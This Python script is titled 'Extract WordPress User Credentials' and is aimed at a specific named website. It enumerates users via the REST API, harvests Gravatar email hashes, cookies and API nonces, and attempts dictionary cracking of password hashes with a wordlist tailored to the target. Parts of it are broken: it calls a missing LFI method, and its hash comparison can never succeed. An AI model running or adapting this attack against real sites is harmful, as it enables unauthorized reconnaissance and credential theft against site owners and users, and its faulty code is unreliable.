#!/usr/bin/env python3
"""
Extract WordPress User Credentials
"""

import requests
import json
import base64
import hashlib

class UserCredentialExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        
    def extract_via_rest_api(self):
        """Extract user data via REST API"""
        
        users = []
        
        try:
            # Get all users
            response = self.session.get(f"{self.base_url}/wp-json/wp/v2/users")
            if response.status_code == 200:
                users_data = response.json()
                
                for user in users_data:
                    user_info = {
                        'id': user.get('id'),
                        'username': user.get('name'),
                        'slug': user.get('slug'),
                        'url': user.get('url'),
                        'avatar': user.get('avatar_urls', {}).get('96'),
                        'description': user.get('description'),
                        'link': user.get('link'),
                    }
                    
                    # Try to get email from Gravatar
                    if user.get('avatar_urls'):
                        gravatar_url = user['avatar_urls'].get('96', '')
                        email_hash = gravatar_url.split('/')[-1].split('?')[0]
                        user_info['gravatar_hash'] = email_hash
                    
                    users.append(user_info)
                    print(f"[+] User: {user_info['username']} (ID: {user_info['id']})")
                    
        except Exception as e:
            print(f"[-] Error extracting users: {e}")
        
        return users
    
    def extract_cookies_and_tokens(self):
        """Extract WordPress cookies and authentication tokens"""
        
        tokens = {}
        
        # Check for common WordPress cookies
        try:
            response = self.session.get(f"{self.base_url}/wp-admin/")
            
            for cookie in response.cookies:
                if 'wordpress' in cookie.name or 'wp-' in cookie.name:
                    tokens[cookie.name] = cookie.value
                    print(f"[+] Cookie found: {cookie.name}={cookie.value[:20]}...")
                    
        except Exception as e:
            print(f"[-] Error extracting cookies: {e}")
        
        # Extract nonce tokens
        try:
            response = self.session.get(f"{self.base_url}/wp-admin/")
            if 'wpApiSettings' in response.text:
                import re
                match = re.search(r'wpApiSettings\s*=\s*({[^;]+});', response.text)
                if match:
                    settings = eval(match.group(1))
                    if 'nonce' in settings:
                        tokens['rest_nonce'] = settings['nonce']
                        print(f"[+] REST API Nonce: {settings['nonce']}")
        except:
            pass
        
        return tokens
    
    def extract_hashed_passwords(self):
        """Extract hashed passwords from WordPress database"""
        
        # Try to get hashed passwords via various methods
        
        methods = [
            self.extract_via_rest_api,
            self.extract_via_lfi
        ]
        
        passwords = []
        
        for method in methods:
            try:
                result = method()
                if result:
                    passwords.extend(result)
            except:
                pass
        
        return passwords
    
    def crack_password_hash(self, hash_value, wordlist=None):
        """Attempt to crack WordPress password hash"""
        
        if not wordlist:
            wordlist = [
                'password', 'admin', 'esanya', 'tysons', '123456',
                'wordpress', 'wpadmin', 'admin123', 'password123',
                'esanya123', 'tysons123', 'Tysons2024', 'Admin@2024'
            ]
        
        # WordPress uses phpass hash format: $P$B...
        for password in wordlist:
            # Calculate phpass hash
            import phpass
            hasher = phpass.PasswordHash(8, True)
            hash_check = hasher.HashPassword(password)
            
            if hash_check == hash_value:
                print(f"[!] Password cracked: {password}")
                return password
        
        return None

# Execute user extraction
extractor = UserCredentialExtractor("https://www.tysons.co.ke/properties")
users = extractor.extract_via_rest_api()
tokens = extractor.extract_cookies_and_tokens()

print(f"\n[+] Total Users Found: {len(users)}")
print(f"[+] Tokens Found: {len(tokens)}")
